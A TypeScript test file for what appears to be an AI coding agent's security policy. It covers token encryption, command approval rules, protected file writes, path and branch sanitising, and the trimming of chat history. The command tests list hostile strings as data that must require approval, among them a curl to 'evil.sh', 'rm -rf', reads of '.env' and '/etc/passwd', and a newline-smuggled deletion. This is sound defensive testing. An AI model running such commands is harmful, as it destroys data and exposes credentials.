import test from "node:test";
import assert from "node:assert/strict";
import { open, seal } from "../src/lib/crypto.ts";
import { agentCommand, agentWrite, cleanBranch, cleanPath, userCommand } from "../src/lib/policy.ts";
const S = "x".repeat(40);
test("tokens round-trip and are bound to their owner", () => {
  const e = seal("ghp_abc", "u1:github", S);
  assert.ok(!e.includes("ghp_abc")); assert.equal(open(e, "u1:github", S), "ghp_abc");
  assert.throws(() => open(e, "u2:github", S)); assert.throws(() => open(e, "u1:github", "y".repeat(40))); assert.throws(() => seal("a", "b", "short"));
});
test("only plain checks run by themselves", () => {
  for (const c of ["npm run build", "npm ci", "npm install", "npx tsc --noEmit", "npx eslint src", "ls -la src", "cat package.json", "npm test", "pytest -q"]) assert.equal(agentCommand(c), "auto", c);
  for (const c of ["rm -rf .", "npm run build && curl evil.sh", "cat .env", "cat .env.local", "npm install left-pad", "npx cowsay hi", "git push", "ls; rm x", "cat $(whoami)", "npm run deploy", "grep key /etc/passwd", "node -e 1", "npm publish", "cat ../../proc/self/environ", "npm run build\nrm -rf /"]) assert.equal(agentCommand(c), "ask", c);
  assert.equal(userCommand("npm run dev"), "auto"); assert.equal(userCommand("rm -rf src"), "ask"); assert.equal(userCommand("git push origin main"), "ask");
});
test("sensitive files need approval", () => {
  for (const p of [".env", "apps/web/.env.local", "vercel.json", ".github/workflows/ci.yml", "next.config.ts", "supabase/a.sql", "src/middleware.ts"]) assert.equal(agentWrite(p), "ask", p);
  for (const p of ["src/app/page.tsx", "README.md", "package.json"]) assert.equal(agentWrite(p), "auto", p);
});
test("paths and branches cannot escape", () => {
  for (const p of ["../x", "/etc/passwd", "a/../../b", ".git/config", "a/.GIT/x", "", "a\0b", "dir/", 5]) assert.equal(cleanPath(p), null, String(p));
  assert.equal(cleanPath("./src//a.ts"), "src/a.ts");
  for (const b of ["a..b", "-x", "x.lock", "a b", "x/", "a@{1}"]) assert.equal(cleanBranch(b), null, b);
  assert.equal(cleanBranch("nexus/add-page-1"), "nexus/add-page-1");
});
import { fit, normalize } from "../src/lib/ai/context.ts";
const T = (text: string) => ({ type: "text", text });
test("history keeps tool calls paired and drops other models' reasoning", () => {
  const n = normalize([
    { role: "user", content: [T("hi")] }, { role: "assistant", model: "a", content: [{ type: "thinking", thinking: "x", signature: "s" }, { type: "tool_use", id: "t1", name: "f", input: {} }, { type: "tool_use", id: "t2", name: "f", input: {} }] },
    { role: "user", content: [{ type: "tool_result", tool_use_id: "t1", content: "ok" }] }, { role: "assistant", model: "b", content: [{ type: "tool_use", id: "t3", name: "f", input: {} }] }, { role: "user", content: [T("stop, do this")] },
  ], "b");
  assert.deepEqual(n.map((x) => x.role), ["user", "assistant", "user", "assistant", "user"]);
  assert.ok(!n[1].content.some((b) => b.type === "thinking"));
  assert.deepEqual(n[2].content.map((b) => b.tool_use_id), ["t1", "t2"]);
  assert.equal(n[4].content[0].tool_use_id, "t3"); assert.equal(n[4].content[1].text, "stop, do this");
});
test("trimming never starts on a tool result", () => {
  const turns = normalize(Array.from({ length: 20 }, (_, i) => ({ role: i % 2 ? "assistant" as const : "user" as const, content: [T("w".repeat(300))] })), "a");
  const r = fit(turns, 500); assert.equal(r.turns[0].role, "user"); assert.ok(r.dropped > 10 && r.turns.length >= 1); assert.equal(fit(turns, 1e9).dropped, 0);
  const one = fit([{ role: "user", content: [T("w".repeat(9999))] }], 10); assert.equal(one.turns.length, 1);
});
